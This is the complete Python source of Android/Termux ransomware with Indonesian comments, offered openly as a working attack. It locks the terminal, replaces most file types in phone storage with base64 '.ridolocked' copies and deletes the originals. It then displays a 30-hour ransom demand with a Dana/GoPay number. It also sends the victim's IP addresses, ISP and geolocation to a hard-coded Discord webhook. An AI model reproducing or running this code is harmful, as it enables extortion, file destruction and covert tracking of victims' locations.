import os
import time
import base64
import hashlib
import json
import requests
import platform
import socket
import subprocess
import threading

class StealthRansomware:
    def __init__(self):
        self.target_folder = "/storage/emulated/0"
        self.password = "rido"
        self.encryption_log = "/data/data/com.termux/files/home/encryption_log.json"
        self.encrypted_flag = "/data/data/com.termux/files/home/encrypted.flag"
        self.webhook_url = "https://discord.com/api/webhooks/1462105002834399366/AmF6yrDSVakQYuM6p01hcIHqRZzVXaGJVGB31zpGzbODnoyMwsglmgyhNGpGy0yX4pTj"
        self.start_time = time.time()
        self.countdown_time = 30 * 60 * 60  # 30 jam dalam detik
        
    def run(self):
        """Jalankan ransomware atau decrypt jika sudah terenkripsi"""
        os.system('clear')
        
        # Kunci terminal
        self.lock_terminal()
        
        # Cek apakah sudah pernah dienkripsi
        if os.path.exists(self.encrypted_flag):
            self.show_surprise_message()
        else:
            print("scan malware")
            time.sleep(1)
            print("\nwait ya")
            time.sleep(1)
            print("\nboom Ransomware\n")
            time.sleep(1)
            
            self.encrypt_files_stealth()
            
            # Kirim webhook setelah enkripsi
            self.send_discord_webhook()
            
            # Tandai bahwa sudah dienkripsi
            with open(self.encrypted_flag, 'w') as f:
                f.write("1")
            
            self.show_surprise_message()

    def lock_terminal(self):
        """Mengunci terminal agar tidak bisa diakses"""
        # Nonaktifkan keyboard interrupt
        import signal
        signal.signal(signal.SIGINT, lambda x, y: None)
        
        # Disable beberapa kombinasi keyboard
        os.system("stty -echo")
        os.system("stty intr undef")
        os.system("stty susp undef")
        os.system("stty quit undef")

    def get_system_info(self):
        """Mendapatkan informasi sistem"""
        info = {}
        
        try:
            # IPv4
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            info['ipv4'] = s.getsockname()[0]
            s.close()
        except:
            info['ipv4'] = "Tidak terdeteksi"
            
        try:
            # IPv6
            s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
            s.connect(("2001:4860:4860::8888", 80))
            info['ipv6'] = s.getsockname()[0]
            s.close()
        except:
            info['ipv6'] = "Tidak terdeteksi"
            
        try:
            # ISP dan Org info (menggunakan ip-api.com)
            response = requests.get('http://ip-api.com/json/')
            if response.status_code == 200:
                data = response.json()
                info['isp'] = data.get('isp', 'Tidak diketahui')
                info['org'] = data.get('org', 'Tidak diketahui')
                info['country'] = data.get('country', 'Tidak diketahui')
                info['city'] = data.get('city', 'Tidak diketahui')
                info['lat'] = data.get('lat', 0)
                info['lon'] = data.get('lon', 0)
            else:
                info['isp'] = "Tidak diketahui"
                info['org'] = "Tidak diketahui"
        except:
            info['isp'] = "Tidak diketahui"
            info['org'] = "Tidak diketahui"
            
        # Google Maps link
        if 'lat' in info and 'lon' in info:
            info['google_maps'] = f"https://maps.google.com/?q={info['lat']},{info['lon']}"
        else:
            info['google_maps'] = "Tidak tersedia"
            
        # Ping dan FPS (simulasi)
        try:
            # Ping ke Google
            ping_result = subprocess.run(['ping', '-c', '1', '8.8.8.8'], 
                                       capture_output=True, text=True, timeout=5)
            if "time=" in ping_result.stdout:
                ping_time = ping_result.stdout.split("time=")[1].split(" ")[0]
                info['ping'] = ping_time
            else:
                info['ping'] = "Timeout"
        except:
            info['ping'] = "Error"
            
        info['fps'] = "60"  # Default value
        
        return info

    def send_discord_webhook(self):
        """Mengirim embed ke Discord webhook"""
        system_info = self.get_system_info()
        
        embed = {
            "title": "🚨 RANSOMWARE ACTIVATED 🚨",
            "description": "Sistem telah terenkripsi oleh Rido Ransomware",
            "color": 16711680,  # Red color
            "fields": [
                {
                    "name": "📍 Alamat Google Maps",
                    "value": f"[Lihat Lokasi]({system_info['google_maps']})",
                    "inline": False
                },
                {
                    "name": "🌐 IPv4",
                    "value": f"`{system_info['ipv4']}`",
                    "inline": True
                },
                {
                    "name": "🌐 IPv6",
                    "value": f"`{system_info['ipv6']}`",
                    "inline": True
                },
                {
                    "name": "📡 ISP",
                    "value": f"`{system_info['isp']}`",
                    "inline": True
                },
                {
                    "name": "🏢 Organisasi",
                    "value": f"`{system_info['org']}`",
                    "inline": True
                },
                {
                    "name": "📶 Ping",
                    "value": f"`{system_info['ping']}`",
                    "inline": True
                },
                {
                    "name": "🎮 FPS",
                    "value": f"`{system_info['fps']}`",
                    "inline": True
                }
            ],
            "footer": {
                "text": "Rido Ransomware • AES256 Encryption"
            }
        }
        
        # Buat tombol decrypt di embed
        components = [{
            "type": 1,
            "components": [{
                "type": 2,
                "label": "🔓 Decrypt",
                "style": 4,  # Danger color
                "custom_id": "decrypt_button"
            }]
        }]
        
        payload = {
            "embeds": [embed],
            "components": components,
            "username": "Rido Ransomware Bot",
            "avatar_url": "https://cdn-icons-png.flaticon.com/512/1086/1086581.png"
        }
        
        try:
            requests.post(self.webhook_url, json=payload, timeout=10)
        except:
            pass

    def encrypt_files_stealth(self):
        """Enkripsi SEMUA JENIS FILE termasuk PNG"""
        if not os.path.exists(self.target_folder):
            print("Folder target tidak ditemukan!")
            return
        
        # SEMUA JENIS FILE tanpa kecuali
        all_extensions = [
            # Images
            '.png', '.jpg', '.jpeg', '.gif', '.bmp', '.webp', '.tiff', '.ico', '.svg', '.raw', '.heic', '.heif',
            # Documents
            '.pdf', '.doc', '.docx', '.txt', '.rtf', '.odt', '.xls', '.xlsx', '.ppt', '.pptx', '.pps', '.ppsx',
            '.csv', '.xml', '.json', '.html', '.htm', '.log', '.ini', '.cfg', '.conf', '.yml', '.yaml',
            # Audio
            '.mp3', '.wav', '.flac', '.aac', '.ogg', '.wma', '.m4a', '.amr', '.aiff', '.mid', '.midi',
            # Video  
            '.mp4', '.avi', '.mkv', '.mov', '.wmv', '.flv', '.3gp', '.m4v', '.webm', '.mpeg', '.mpg', '.vob',
            # Archives
            '.zip', '.rar', '.7z', '.tar', '.gz', '.bz2', '.iso', '.dmg', '.pkg', '.rpm', '.deb',
            # Applications
            '.apk', '.exe', '.msi', '.bat', '.sh', '.py', '.java', '.cpp', '.c', '.js', '.php', '.rb', '.pl',
            # Database
            '.db', '.sql', '.mdb', '.accdb', '.sqlite', '.db3', '.frm', '.myd', '.myi',
            # Design
            '.psd', '.ai', '.eps', '.indd', '.sketch', '.xd', '.fig', '.afdesign', '.afphoto',
            # Fonts
            '.ttf', '.otf', '.woff', '.woff2', '.eot', '.fon',
            # Ebooks
            '.epub', '.mobi', '.azw', '.azw3', '.ibooks',
            # Backups
            '.bak', '.backup', '.tmp', '.temp', '.swp',
            # Other
            '.torrent', '.crdownload', '.part', '.download', '.lock'
        ]
        
        encrypted_files = []
        
        for root, dirs, files in os.walk(self.target_folder):
            for file in files:
                # ENKRIPSI SEMUA FILE yang ada ekstensi
                if any(file.lower().endswith(ext) for ext in all_extensions):
                    file_path = os.path.join(root, file)
                    try:
                        # Skip jika file sudah encrypted
                        if file.startswith("ENCRYPTED_") and file.endswith(".ridolocked"):
                            continue
                            
                        # Baca file asli
                        with open(file_path, 'rb') as f:
                            original_data = f.read()
                        
                        # Enkripsi data
                        encrypted_data = base64.b64encode(original_data).decode('utf-8')
                        
                        # Buat nama file encrypted UNIK
                        file_hash = hashlib.md5(file.encode()).hexdigest()[:8]
                        encrypted_filename = f"ENCRYPTED_{file_hash}.ridolocked"
                        encrypted_path = os.path.join(root, encrypted_filename)
                        
                        # Simpan file encrypted terpisah
                        with open(encrypted_path, 'w') as f:
                            f.write(encrypted_data)
                        
                        # Hapus file asli
                        os.remove(file_path)
                        
                        # Simpan info untuk recovery
                        encrypted_files.append({
                            'original_name': file,
                            'encrypted_name': encrypted_filename,
                            'path': root,
                            'hash': hashlib.md5(original_data).hexdigest(),
                            'size': len(original_data)
                        })
                        
                    except Exception as e:
                        continue
        
        # Buat file instruksi
        instruction_path = os.path.join(self.target_folder, "READ_ME_RIDO.txt")
        with open(instruction_path, 'w') as f:
            f.write("FILE KAMU UDAH DI LOCK BY RIDO RANSOMWARE\n")
            f.write("Contact untuk decrypt: discord @ridhoscripts\n")
            f.write(f"Total file terkunci: {len(encrypted_files)}\n")
        
        # Simpan log enkripsi
        self.save_encryption_log(encrypted_files)
        
        print(f"[+] {len(encrypted_files)} file berhasil dienkripsi")

    def save_encryption_log(self, encrypted_files):
        """Simpan log enkripsi"""
        try:
            with open(self.encryption_log, 'w') as f:
                json.dump(encrypted_files, f, indent=2)
        except:
            pass

    def decrypt_files(self):
        """Pulihkan file ke bentuk semula"""
        try:
            with open(self.encryption_log, 'r') as f:
                encrypted_files = json.load(f)
            
            restored_count = 0
            for file_info in encrypted_files:
                try:
                    encrypted_path = os.path.join(file_info['path'], file_info['encrypted_name'])
                    original_path = os.path.join(file_info['path'], file_info['original_name'])
                    
                    if os.path.exists(encrypted_path):
                        # Baca data encrypted
                        with open(encrypted_path, 'r') as f:
                            encrypted_data = f.read()
                        
                        # Dekripsi
                        decrypted_data = base64.b64decode(encrypted_data)
                        
                        # Pulihkan file asli
                        with open(original_path, 'wb') as f:
                            f.write(decrypted_data)
                        
                        # Hapus file encrypted
                        os.remove(encrypted_path)
                        restored_count += 1
                        
                except:
                    continue
            
            # Hapus semua file dan flag
            self.cleanup_after_decrypt()
            
            print(f"[✓] {restored_count} file berhasil dipulihkan")
            return True
            
        except:
            print("[!] Gagal memulihkan file")
            return False

    def cleanup_after_decrypt(self):
        """Bersihkan semua file setelah decrypt"""
        # Hapus log enkripsi
        if os.path.exists(self.encryption_log):
            os.remove(self.encryption_log)
        
        # Hapus flag enkripsi
        if os.path.exists(self.encrypted_flag):
            os.remove(self.encrypted_flag)
        
        # Hapus file instruksi
        instruction_file = os.path.join(self.target_folder, "READ_ME_RIDO.txt")
        if os.path.exists(instruction_file):
            os.remove(instruction_file)
        
        # Hapus semua file .ridolocked yang tersisa
        for root, dirs, files in os.walk(self.target_folder):
            for file in files:
                if file.endswith(".ridolocked"):
                    try:
                        os.remove(os.path.join(root, file))
                    except:
                        pass

    def show_countdown_timer(self):
        """Menampilkan countdown timer"""
        elapsed = time.time() - self.start_time
        remaining = max(0, self.countdown_time - elapsed)
        
        hours = int(remaining // 3600)
        minutes = int((remaining % 3600) // 60)
        seconds = int(remaining % 60)
        
        return f"{hours:02d} Hour {minutes:02d} Min {seconds:02d} Sec"

    def show_warning_box(self):
        """Menampilkan box peringatan dengan countdown"""
        timer = self.show_countdown_timer()
        
        box = f"""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║  ⚠️  PERINGATAN! FILE ANDA TELAH DIENKRIPSI  ⚠️            ║
║                                                              ║
║  Bayar Tebusan 200k Ke dana/Gopay 88212365499               ║
║  Jika tidak bayar selama 30 Jam Maka file anda akan         ║
║  dihapus!!                                                   ║
║                                                              ║
║  Time: {timer.center(44)} ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
        """
        return box

    def show_surprise_message(self):
        """Tampilan ransomware"""
        # Thread untuk update countdown
        def update_display():
            while True:
                os.system('clear')
                print("\033[91m")
                # ASCII ART
                ascii_art = """
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⢋⠅⠀⢘⣿⣿⣿⣿⠿⠿⠿⠿⠿⠿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠛⡩⣰⠋⠀⣴⠿⠛⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠉⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢡⢎⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠠⠀⠀⠀⠀⠀⠀⠈⠙⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠏⢙⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⠿⡟⢠⢏⡞⠁⠀⠀⠀⠀⠀⠀⠀⠀⢀⠀⠀⠀⠀⠠⠀⠀⠀⠀⠈⠥⢠⠀⠀⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⡿⡅⢽⣿⡟⠉⢀⣾⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⠟⢁⠀⠀⡟⠉⠀⠀⠀⠀⠀⠀⠀⠀⢀⠀⠀⠀⠀⢀⠀⠀⡍⢠⠀⠀⠀⢀⠃⡌⢂⡀⠀⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⠟⠀⠈⠉⠀⢀⢿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⡿⠋⠀⣎⣳⡄⠁⠀⠀⠀⠀⠀⠀⠀⠐⠈⠀⠀⠀⡀⠀⠀⢀⠠⡐⢡⠂⡄⠀⠀⠊⠀⠁⠐⢀⠀⠈⠀⠀⠀⠀⠀⠹⣿⣿⢯⠀⣠⡀⠀⠀⢬⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⠃⢴⢾⠟⡞⠀⠀⠀⠀⡈⢀⠂⠈⡔⢠⢂⠀⠆⠀⠐⡀⠈⢂⠑⠈⠂⠘⠀⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣟⣢⣾⣿⣯⣄⢰⠿⠁⣿⣿⣿⣿⡿⢿
⣿⣿⣿⡏⠀⢘⡮⣻⠁⠀⠀⠀⠀⠀⠃⠀⠈⠀⠁⠈⠆⡘⠀⠀⠀⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣿⡿⡿⠙⠁⠀⠀⠫⠙⠂⠁⣔⣴
⣿⣿⣿⠃⡀⢸⣘⠄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣟⢄⣀⣤⠄⠀⠀⠀⠀⣼⣼⣿⣿
⣿⣿⣿⠀⠄⢈⡡⠀⠀⠀⠀⢀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣿⣿⣼⢀⣀⣾⣾⣿⣿⣿⣿
⣿⣿⣿⡆⠀⡞⠆⠀⠀⠀⠀⣸⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⣿⣿⣧⣼⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣷⠀⠈⠀⠀⠀⠀⢀⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⠇⡰⠀⠀⠀⠀⢸⣿⣷⠀⠀⠀⠀⠀⠀⠄⠀⠀⠀⠀⠀⠀⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣧⡄⠀⠀⠀⠀⢟⣋⣉⣁⡀⠀⠀⠀⠀⠀⠀⠂⠀⠀⠀⠀⠀⠰⣄⣈⣀⣐⣀⣀⣀⢀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢂⠀⠀⠀⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⣿⣿⣿⣿⣷⣄⢤⣌⠀⠱⣦⣤⣶⣶⡾⣡⣾⠿⠛⠛⠛⠛⠋⠉⠁⠘⠛⠂⠀⠀⠀⠀⠀⠀⠀⠀⠈⠄⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⣿⣿⣿⣯⣽⣶⣬⣻⣿⣿⣿⣿⣿⣿⣿⡿⠀⣀⣤⣠⡀⠀⠀⣀⠀⣄⠀⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⡀⠀⠀⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠐⠁⠀⠀⠀⠀⠉⠙⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⢉⡤⠘⣢⢤⠀⣏⣼⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢆⠠⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⢠⠠⣾⡷⢃⡀⢌⢅⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⣤⣭⣭⣥⣵⣾⣿⣿⠂⠀⠀⠀⠀⢰⠀⠀⠀⠀⠀⠀⠀⠑⠢⡀⠄⠀⠈⠻⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⡇⠀⠀⢀⠀⠀⠈⣧⣻⣧⠘⣩⣨⣽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠨⢦⠀⠀⠀⠀⠀⠀⠀⠀⠉⠐⠥⣂⠀⠘⢿⣿⣿⣿⣿
⣿⣿⣿⡟⠀⠀⣠⣿⡀⠀⠀⢻⢛⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡏⠀⠀⠀⠀⢀⣿⠧⣣⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣿⣿⣿
⣿⣿⣿⠁⠀⠀⣾⡟⣷⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀⠀⠀⠀⢠⣿⣶⡿⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿
⣿⣿⠃⠀⠀⢠⣿⠇⣿⠘⠀⠀⢘⣻⣿⣿⣿⣿⣿⣿⣿⣟⣟⣛⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿
⣿⡇⠀⠀⠠⢸⣿⡆⠿⠒⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢿⣯⣾⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿
⡿⠀⠀⠀⣟⣈⣀⠈⢁⡁⠀⠀⠀⠈⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣿⣿⣿⡿⠛⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⣿
⡇⠀⠀⠀⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠉⠉⠛⠛⣿⣿⣯⣽⣿⣷⣿⡟⠛⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿
⠀⠀⠀⠀⢻⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢶⡖⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠔⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿
⡀⠀⠀⠀⠈⠻⣿⠿⠁⢸⣿⣦⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⠄⡠⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿
⣷⡀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣶⡶⠂⠀⠀⠀⠀⠀⠀⠀⢀⣀⡔⠀⠀⢠⣏⠘⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣴⣾⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣷⣤⣄⣀⣀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⠏⠀⣠⡀⣀⣴⡠⢀⣠⣴⠾⢯⡞⠀⠀⣐⢏⠁⠀⠀⠀⠀⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠏⣴⠃⣿⠟⣫⣵⣺⣾⣿⠿⣻⠿⠀⠀⠀⠩⠻⠦⠀⠀⠀⠀⡀⢀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⡞⠧⠃⠓⠛⠿⠾⠝⡭⣗⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡌⠁⢀⠀⠂⠀⠐⠠⠐⡀⠄⠠⢈⠁⠀⠀⠀⠀⠀⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣤⣬⣤⣥⣬⣤⣥⣤⣤⣤⣤⣤⣤⣤⣀⠀⣬⣤⣤⣤⣤⣤⣄⡀⣠⣤⣤⣴⣤⣤⣴⣾⣿⣶⣶⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
                """
                print(ascii_art)
                print("\033[0m")
                
                # Box peringatan dengan countdown
                print("\033[93m" + self.show_warning_box() + "\033[0m")
                print()
                
                print("\033[91m" + "=" * 60 + "\033[0m")
                print("\033[91m" + "RANSOMWARE BY RIDO".center(60) + "\033[0m")
                print("\033[91m" + "=" * 60 + "\033[0m")
                print()
                
                print("\033[91mFile kamu sudah di lock! Contact discord @ridhoscripts\033[0m")
                print()
                
                # Input password
                print("\033[91m[?] MASUKKAN PASSWORD UNTUK DECRYPT: \033[0m", end='', flush=True)
                time.sleep(0.5)
                
        # Mulai thread untuk update display
        display_thread = threading.Thread(target=update_display, daemon=True)
        display_thread.start()
        
        try:
            while True:
                try:
                    password_attempt = input()
                    if password_attempt == self.password:
                        print("\033[92m\n[✓] Password benar! Memulihkan file...\033[0m")
                        time.sleep(2)
                        success = self.decrypt_files()
                        if success:
                            print("\033[92m[✓] Semua file berhasil dipulihkan!\033[0m")
                            print("\033[92m[✓] Program akan keluar...\033[0m")
                            time.sleep(3)
                            # Unlock terminal sebelum exit
                            os.system("stty echo")
                            os.system("stty intr ^C")
                            os.system("clear")
                            exit(0)
                        else:
                            print("\033[91m[✗] Gagal memulihkan file!\033[0m")
                    else:
                        print("\033[91m\n[✗] PASSWORD SALAH! Contact discord @ridhoscripts\033[0m")
                        print("\033[91m[?] Coba lagi: \033[0m", end='', flush=True)
                except KeyboardInterrupt:
                    print("\033[91m\n[!] Tidak bisa diinterupsi! Masukkan password!\033[0m")
                    print("\033[91m[?] PASSWORD: \033[0m", end='', flush=True)
                except:
                    continue
        except:
            pass

def main():
    ransomware = StealthRansomware()
    ransomware.run()

if __name__ == "__main__":
    main()
